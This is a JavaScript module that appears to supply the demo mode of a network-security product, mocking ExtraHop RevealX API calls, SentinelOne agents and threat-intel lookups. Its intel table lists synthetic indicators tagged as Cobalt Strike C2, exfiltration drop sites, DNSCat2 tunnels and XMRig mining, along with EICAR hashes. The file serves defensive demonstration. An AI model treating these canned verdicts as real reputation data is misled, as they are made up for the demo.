// ---------- RevealX API ----------
const notFound = () => Object.assign(new Error('ExtraHop HTTP 404 (not found)'), { status: 404 });
const deviceNames = d => [d.display_name, d.default_name, d.custom_name, d.dns_name, d.dhcp_name, d.netbios_name];
const ipNum = ip => ip.split('.').reduce((n, x) => n * 256 + Number(x), 0);
function inCidr(ip, operand) {
  if (!ip) return false;
  const [net, bits] = operand.split('/');
  if (bits === undefined) return ip === net;
  const mask = Number(bits) ? (0xffffffff << (32 - Number(bits))) >>> 0 : 0;
  return ((ipNum(ip) & mask) >>> 0) === ((ipNum(net) & mask) >>> 0);
}
function deviceFilter(d, f) {
  if (!f) return true;
  if (f.operator === 'and') return f.rules.every(r => deviceFilter(d, r));
  if (f.operator === 'or') return f.rules.some(r => deviceFilter(d, r));
  if (f.field === 'ipaddr') return f.operator === 'exists' ? Boolean(d.ipaddr4) : inCidr(d.ipaddr4, f.operand);
  if (f.field === 'role') return d.role === f.operand;
  const re = new RegExp(f.operand, 'i');
  if (f.field === 'macaddr') return re.test(d.macaddr);
  if (f.field === 'name') return deviceNames(d).some(n => n && re.test(n));
  return false;
}

/** Answers one RevealX REST call (method and path below /api/v1) the way an appliance would. */
async function extrahop(method, p, body = {}) {
  const copy = v => JSON.parse(JSON.stringify(v));
  if (method === 'GET' && p === '/extrahop') return { version: '9.6.1.1950', platform: 'extrahop', display_host: 'revealx.example.com', hostname: 'eda01' };
  if (method === 'GET' && p === '/networks') return [{ id: 1, node_id: null, appliance_uuid: APPLIANCE, name: 'Capture 1' }];
  if (method === 'GET' && p === '/detections/formats') return copy(FORMATS);
  let m = /^\/devices\/(\d+)$/.exec(p);
  if (method === 'GET' && m) { const d = DEVICES.find(x => x.id === Number(m[1])); if (!d) throw notFound(); return copy(d); }
  m = /^\/detections\/(\d+)$/.exec(p);
  if (method === 'GET' && m) { const d = detById.get(Number(m[1])); if (!d) throw notFound(); return copy(d); }
  if (method === 'POST' && p === '/detections/search') {
    const from = Number(body.from) || 0;
    const list = DETECTIONS.filter(d => d.mod_time >= from).sort((a, b) => b.mod_time - a.mod_time);
    const offset = Number(body.offset) || 0;
    return copy(list.slice(offset, offset + (Number(body.limit) || 200)));
  }
  if (method === 'POST' && p === '/devices/search') {
    const from = Number(body.active_from) || 0;
    const list = DEVICES.filter(d => d.last_seen_time >= from && deviceFilter(d, body.filter)).sort((a, b) => a.id - b.id);
    const offset = Number(body.offset) || 0;
    return copy(list.slice(offset, offset + (Number(body.limit) || 100)));
  }
  if (method === 'POST' && p === '/records/search') return { records: [], total: 0 };
  throw notFound();
}

// ---------- SentinelOne agents ----------
// Most PCs and servers carry an agent. Built in to show what Sync finds: three endpoints without one, two silent agents,
// a re-imaged laptop under a new name, a VPN client matched by IP only, infected hosts, and remote laptops RevealX never sees.
const AGENTS = [];
const NO_AGENT = new Set(['ACME-LT-0133', 'ACME-WS-0207', 'ACME-SRV-APP02']);
const SILENT = { 'ACME-LT-0118': 13, 'ACME-SRV-BKP01': 9 };
const THREATS = { 'ACME-LT-0142': 2, 'ACME-WS-0211': 1 };
let agentId = 2049117301000000000n;
function addAgent(name, ip, macaddr, o = {}) {
  agentId += BigInt(between(1000, 90000));
  const server = /SRV|CLD/.test(name);
  const silentDays = o.silentDays;
  AGENTS.push({
    id: String(agentId), computerName: name,
    osName: server ? 'Windows Server 2022 Standard' : pick(['Windows 11 Enterprise', 'Windows 11 Enterprise', 'Windows 10 Enterprise']),
    siteName: o.site || (server ? 'Acme Datacenter' : 'Acme HQ'), groupName: server ? 'Servers' : 'Workstations',
    agentVersion: pick(['24.2.3.471', '24.2.3.471', '24.1.5.277']),
    infected: Boolean(THREATS[name]), activeThreats: THREATS[name] || 0,
    isActive: !silentDays, lastActiveDate: new Date(NOW - (silentDays ? silentDays * DAY + 3 * HOUR : between(1, 25) * MIN)).toISOString(),
    networkInterfaces: [{ inet: [ip], physical: macaddr || '00:00:00:00:00:00' }], lastIpToMgmt: o.mgmtIp || ip,
  });
}
for (const d of DEVICES) {
  if (!/^ACME-(LT|WS|SRV)-/.test(d.display_name) || NO_AGENT.has(d.display_name)) continue;
  // ACME-LT-0127 was re-imaged and enrolled as ACME-LT-0198: same hardware (MAC), new hostname.
  const name = d.display_name === 'ACME-LT-0127' ? 'ACME-LT-0198' : d.display_name;
  addAgent(name, d.ipaddr4, d.macaddr, { silentDays: SILENT[name] });
}
// Remote laptops and cloud servers RevealX does not see; one of them is on the VPN right now (matched by IP only).
for (const n of [161, 162, 163, 164, 165, 166]) addAgent(`ACME-LT-0${n}`, `192.168.1.${between(20, 200)}`, mac(n % 2 ? 'Dell' : 'Lenovo'), { site: 'Acme Remote', mgmtIp: n === 164 ? '10.60.0.23' : '' });
const vpnAgent = AGENTS.find(a => a.computerName === 'ACME-LT-0164');
vpnAgent.networkInterfaces.push({ inet: ['10.60.0.23'], physical: '00:00:00:00:00:00' });
addAgent('ACME-CLD-WEB03', '172.31.12.40', mac('VMware'), { site: 'Acme Cloud' });
addAgent('ACME-CLD-APP01', '172.31.12.55', mac('VMware'), { site: 'Acme Cloud' });
AGENTS.sort((a, b) => a.computerName.localeCompare(b.computerName));

async function s1(p) {
  if (p === 'agents') return { data: JSON.parse(JSON.stringify(AGENTS)), pagination: { nextCursor: null, totalItems: AGENTS.length } };
  throw Object.assign(new Error('Not available in demo mode'), { status: 404 });
}

// ---------- Threat intel ----------
// Canned answers per source. The indicators of the demo incident come back malicious; anything else is clean or unknown.
const BAD = {
  [C2_IP]: { family: 'Cobalt Strike', tags: ['c2', 'cobaltstrike', 'beacon'], vt: 14, abuse: 96, country: 'NL', as: 'Example Hosting B.V.', asn: 64501 },
  [C2_DOMAIN]: { family: 'Cobalt Strike', tags: ['c2', 'cobaltstrike'], vt: 11, registrar: 'Example Registrar, Inc.', created: 21 },
  [DROP_IP]: { family: '', tags: ['exfiltration', 'file-sharing'], vt: 6, abuse: 71, country: 'US', as: 'Example Cloud LLC', asn: 64502 },
  [DROP_DOMAIN]: { family: '', tags: ['file-sharing', 'exfiltration'], vt: 5, registrar: 'Example Registrar, Inc.', created: 40 },
  't.example.org': { family: 'DNSCat2', tags: ['dns-tunnel', 'dnscat'], vt: 9, registrar: 'Example Registrar, Inc.', created: 12 },
  '192.0.2.53': { family: 'DNSCat2', tags: ['dns-tunnel'], vt: 7, abuse: 64, country: 'DE', as: 'Example Networks GmbH', asn: 64503 },
  'pool.example.net': { family: 'XMRig', tags: ['coinminer', 'xmrig'], vt: 8, registrar: 'Example Registrar, Inc.', created: 300 },
  '198.51.100.140': { family: 'XMRig', tags: ['coinminer', 'stratum'], vt: 6, abuse: 55, country: 'SG', as: 'Example Compute Pte', asn: 64504 },
  '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f': { family: 'EICAR-Test-File', tags: ['eicar', 'test-file'], vt: 64, file: 'eicar.com', size: 68 },
  '44d88612fea8a8f36de82e1278abb02f': { family: 'EICAR-Test-File', tags: ['eicar', 'test-file'], vt: 64, file: 'eicar.com', size: 68 },
};
for (const ip of SCANNERS) BAD[ip] = { family: '', tags: ['scanner', 'bruteforce'], vt: between(2, 6), abuse: between(40, 100), country: pick(['US', 'NL', 'DE', 'FR', 'SG']), as: 'Example Transit Ltd', asn: 64510 + between(0, 9), scanner: true };

const iso10 = ms => new Date(ms).toISOString().slice(0, 10);
const hash32 = s => [...s].reduce((h, c) => (Math.imul(h, 31) + c.charCodeAt(0)) | 0, 7) >>> 0;
function intel(id, type, v) {
  const b = BAD[v];
  const file = type !== 'ip' && type !== 'domain';
  const link = {
    virustotal: `https://www.virustotal.com/gui/${type === 'ip' ? 'ip-address' : type === 'domain' ? 'domain' : 'file'}/${v}`,
    abuseipdb: `https://www.abuseipdb.com/check/${v}`, otx: `https://otx.alienvault.com/indicator/${type === 'ip' ? 'ip' : type === 'domain' ? 'domain' : 'file'}/${v}`,
    threatfox: `https://threatfox.abuse.ch/browse.php?search=ioc%3A${v}`, urlhaus: `https://urlhaus.abuse.ch/browse.php?search=${v}`,
    malwarebazaar: `https://bazaar.abuse.ch/browse.php?search=${type}%3A${v}`, hybrid: `https://www.hybrid-analysis.com/search?query=${v}`,
  }[id];
  const seen = iso10(NOW - ((hash32(v) % 200) + 5) * DAY);
  if (!b) {
    // Unknown indicators: VirusTotal and AbuseIPDB know them as clean, the rest have nothing.
    if (id === 'virustotal') return { status: 'clean', summary: '0/93 engines flag as malicious', link, details: [['Detections', '0/93 malicious']], meta: { malicious: 0, suspicious: 0, total: 93, detectedAs: [], tags: [], firstSeen: seen } };
    if (id === 'abuseipdb') return { status: 'clean', summary: 'Abuse confidence 0%, 0 report(s) in 90 days', link, details: [['Abuse score', '0%']], meta: { abuseScore: 0, reports: 0, country: 'US', isp: 'Example Transit Ltd', usage: 'Data Center/Web Hosting/Transit', isTor: false } };
    if (id === 'circl') return { status: 'not_found', summary: 'Not in the known-good file database' };
    return { status: 'not_found', summary: 'No record of this indicator' };
  }
  const fam = b.family ? [b.family] : [];
  switch (id) {
    case 'virustotal': {
      const total = file ? 72 : 93;
      const detectedAs = b.family ? [`${b.family}`, file ? 'EICAR_Test_File' : 'Malware'].slice(0, file ? 2 : 1) : [];
      return {
        status: b.vt >= 5 ? 'malicious' : 'suspicious', summary: `${b.vt}/${total} engines flag as malicious`, family: b.family, link,
        details: [['Detections', `${b.vt}/${total} malicious`], ...(b.country ? [['Country', b.country], ['AS owner', b.as]] : []), ...(b.registrar ? [['Registrar', b.registrar]] : [])],
        meta: {
          malicious: b.vt, suspicious: hash32(v) % 3, total, label: b.family, detectedAs, families: fam, categories: b.scanner ? ['scanner'] : file ? ['test-file'] : ['malware'], tags: b.tags,
          ...(file ? { sha256: type === 'sha256' ? v : '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f', md5: '44d88612fea8a8f36de82e1278abb02f', sha1: '3395856ce81f2b7382dee72602f798b642f14140', size: b.size, fileType: 'COM', name: b.file, names: [b.file, 'eicar.txt'], firstSeen: '2006-05-22', lastSeen: iso10(NOW - 2 * DAY), signed: false } : {}),
          country: b.country, asOwner: b.as, asn: b.asn, network: b.asn ? `${v.split('.').slice(0, 3).join('.')}.0/24` : undefined,
          registrar: b.registrar, created: b.created ? iso10(NOW - b.created * DAY) : undefined, domainCategories: b.registrar ? ['malicious', 'newly registered'] : undefined,
          firstSeen: seen, lastSeen: iso10(NOW - DAY),
        },
      };
    }
    case 'abuseipdb':
      return {
        status: b.abuse >= 75 ? 'malicious' : 'suspicious', summary: `Abuse confidence ${b.abuse}%, ${b.abuse * 3} report(s) in 90 days`, link,
        details: [['Abuse score', `${b.abuse}%`], ['Reports (90d)', String(b.abuse * 3)], ['Country', b.country], ['ISP', b.as]],
        meta: { abuseScore: b.abuse, reports: b.abuse * 3, country: b.country, isp: b.as, usage: 'Data Center/Web Hosting/Transit', isTor: false, lastSeen: iso10(NOW - DAY) },
      };
    case 'otx':
      return {
        status: 'suspicious', summary: `Referenced in ${2 + (hash32(v) % 5)} threat pulse(s)`, family: b.family, link,
        details: [['Pulses', b.scanner ? 'Mass scanning hosts' : `${b.family || 'Data theft'} infrastructure`]],
        meta: {
          pulseCount: 2 + (hash32(v) % 5), families: fam, actors: [], tags: b.tags,
          attack: b.scanner ? [{ id: 'T1595', name: 'Active Scanning' }] : b.tags.includes('dns-tunnel') ? [{ id: 'T1071.004', name: 'DNS' }] : b.tags.includes('coinminer') ? [{ id: 'T1496', name: 'Resource Hijacking' }] : [{ id: 'T1071.001', name: 'Web Protocols' }, { id: 'T1041', name: 'Exfiltration Over C2 Channel' }],
          pulses: [{ id: hex(24), name: b.scanner ? 'Mass scanning hosts' : `${b.family || 'Data theft'} infrastructure`, created: seen }],
        },
      };
    case 'threatfox':
      if (!b.family) return { status: 'not_found', summary: 'No ThreatFox IOC match', link };
      return { status: 'malicious', summary: `1 IOC record(s): ${b.family}`, family: b.family, link, details: [['Malware', b.family], ['Confidence', '90%']], meta: { families: fam, tags: b.tags, threatTypes: ['botnet_cc'], firstSeen: seen } };
    case 'urlhaus':
      return { status: 'not_found', summary: 'Not a known malware distribution host', link };
    case 'malwarebazaar':
      return { status: 'malicious', summary: `Known malware sample: ${b.family}`, family: b.family, link, details: [['Family', b.family], ['File name', b.file]], meta: { families: fam, tags: b.tags, fileName: b.file, delivery: 'web_download' } };
    case 'hybrid':
      return { status: 'malicious', summary: '3 finished sandbox run(s): 3× malicious', family: b.family, link, meta: { families: fam, verdict: 'malicious', reports: 3, maliciousRuns: 3, finishedRuns: 3 } };
    case 'circl':
      return { status: 'not_found', summary: 'Not in the known-good file database' };
    case 'yaraify':
      return { status: 'suspicious', summary: 'Matched 1 YARA rule', details: [['YARA rules', 'EICAR_Test_File']], meta: { yaraRules: ['EICAR_Test_File'], clamav: ['Eicar-Signature'], tags: ['EICAR_Test_File'] } };
    default:
      return { status: 'not_found', summary: 'No record of this indicator' };
  }
}

module.exports = { enabled, CONSOLE, extrahop, s1, intel, TUNING, DEVICES, DETECTIONS, AGENTS };
